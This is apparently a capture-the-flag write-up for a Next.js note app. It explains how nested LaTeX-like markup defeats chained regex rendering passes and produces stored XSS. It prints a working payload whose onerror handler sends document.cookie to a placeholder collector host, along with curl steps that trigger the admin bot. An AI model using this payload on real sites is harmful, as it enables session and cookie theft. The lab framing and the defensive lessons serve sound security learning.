# TeXnotes — web (500)

**Flag:** `FLAG{all_eyez_on_my_markup}`

> Share your LaTeX-flavoured notes. An admin reviews anything you report.

Live instance: `offers.zero-days.shop:PORT` (Next.js).

## TL;DR

The note renderer runs four regex `.replace()` passes over the *same* string in sequence, without re-escaping between them. A `\href` nested inside the URL of an `\includegraphics` makes the first pass mis-count braces and swallow its own closing `">`, and the second pass then injects a real, un-escaped `"` back into that spot — breaking out of the attribute into live HTML. That gives stored XSS, and the admin bot carries a non-HttpOnly `flag` cookie I exfiltrate.

## Recon

Notes accept LaTeX-ish markup. `render.ts` turns it into HTML through four regex passes applied one after another on the same string: images, links, math, styles. Nothing re-escapes the string between passes.

```
renderImages -> <img alt="" src="">
renderLinks  -> <a href="">text</a>
```

## Vulnerability

Because the passes share one string and run in order, I can make the *output* of the first pass become exploitable *input* to the second.

I nest an `\href` inside the `url` argument of an `\includegraphics`. The image pass's brace matcher over-reads and consumes its own `">` terminator; the link pass, running next on the now half-rendered string, writes a genuine un-escaped `"` exactly there. The attribute context closes early and my `onerror` handler lands in the DOM.

## Exploit

Note content:

```
\includegraphics[a]{https://ok.com/\href[z]{https://evil.com/x onerror=fetch('https://COLLECTOR/f?c='+document.cookie)//}}
```

`bot.js` sets a `flag` cookie with `httpOnly:false` before it opens any note that gets reported — so `document.cookie` can read it.

```bash
# create the malicious note
curl -X POST .../api/notes \
  -H 'content-type: application/json' \
  -d '{"content":"...payload above..."}'
# report it so the admin bot renders it
curl -X POST .../api/report \
  -H 'content-type: application/json' \
  -d '{"id":"<uuid>"}'
```

A few seconds later the collector receives:

```
GET /f?c=flag=FLAG{all_eyez_on_my_markup}
```

## Flag

```
FLAG{all_eyez_on_my_markup}
```

## What I learned

- Chained regex transforms over one shared string are fragile: the output of one stage is the input of the next, so escaping has to be re-applied (or, better, build a real AST) between stages.
- A non-HttpOnly secret cookie plus any stored XSS is an immediate account/flag leak.
